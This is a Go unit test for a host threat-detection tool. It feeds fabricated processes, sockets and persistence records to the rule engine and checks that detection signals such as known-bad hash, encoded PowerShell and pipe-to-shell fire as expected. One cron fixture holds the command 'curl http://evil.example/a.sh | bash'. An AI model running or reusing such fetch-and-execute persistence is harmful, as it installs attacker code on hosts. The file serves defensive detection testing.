package rules

import (
	"strings"
	"testing"

	"netguard/internal/intel"
	"netguard/internal/score"
)

func TestHeuristicRulesAndIntel(t *testing.T) {
	db := intel.NewDatabase()
	badHash := strings.Repeat("e", 64)
	db.ParseFeed("sha256", "MalwareBazaar", []byte(badHash+"\n"))
	db.ParseFeed("ip", "Feodo", []byte("198.51.100.99\n"))

	procs := []Process{
		// 1. Known-bad hash -> Critical
		{PID: 100, PPID: 1, Name: "bad.exe", ExePath: "/tmp/bad.exe", SHA256: badHash},
		// 2. Masquerading svchost outside System32 -> High
		{PID: 200, PPID: 1, Name: "svchost.exe", ExePath: `C:\Users\Public\svchost.exe`},
		// 3. Office spawning PowerShell with encoded command -> Critical/High
		{PID: 300, PPID: 1, Name: "WINWORD.EXE", ExePath: `C:\Program Files\Microsoft Office\WINWORD.EXE`, Signed: true, Signer: "Microsoft Corporation"},
		{PID: 301, PPID: 300, Name: "powershell.exe", ExePath: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CmdLine: "powershell.exe -enc SQBFAFgA"},
		// 4. Outbound to known-bad IP -> Critical/High
		{PID: 400, PPID: 1, Name: "beacon", ExePath: "/usr/local/bin/beacon"},
	}
	sockets := []Socket{
		{Protocol: "tcp", LocalIP: "192.168.1.50", LocalPort: 54321, RemoteIP: "198.51.100.99", RemotePort: 443, State: "ESTABLISHED", PID: 400, ProcessName: "beacon"},
		// Exposed unauth Docker API on 0.0.0.0:2375 -> High
		{Protocol: "tcp", LocalIP: "0.0.0.0", LocalPort: 2375, State: "LISTEN", PID: 400, ProcessName: "dockerd"},
		// Loopback Redis should NOT trigger exposed port finding
		{Protocol: "tcp", LocalIP: "127.0.0.1", LocalPort: 6379, State: "LISTEN", PID: 400, ProcessName: "redis-server"},
	}
	persistence := []Persistence{
		{Kind: "cron", Name: "evil", Source: "/etc/cron.d/evil", Command: "curl http://evil.example/a.sh | bash"},
	}

	findings := EvaluateLocal(procs, sockets, persistence, db)
	if len(findings) < 6 {
		t.Fatalf("expected at least 6 findings, got %d: %+v", len(findings), findings)
	}

	hasCode := func(code string) bool {
		for _, f := range findings {
			for _, s := range f.Signals {
				if s.Code == code {
					return true
				}
			}
		}
		return false
	}
	for _, want := range []string{"known_bad_hash", "known_bad_ip", "masquerading_system_binary", "encoded_powershell", "unusual_parent_child", "risky_exposed_port", "pipe_to_shell"} {
		if !hasCode(want) {
			t.Errorf("expected signal %q in findings", want)
		}
	}
	// Ensure loopback Redis did not create a port 6379 finding
	for _, f := range findings {
		if f.Target.Port == 6379 {
			t.Errorf("loopback Redis should not be flagged as exposed: %+v", f)
		}
	}
	// Ensure known_bad_hash is Critical
	if findings[0].Severity != score.SeverityCritical {
		t.Errorf("expected top finding to be CRITICAL, got %s", findings[0].Severity)
	}
}
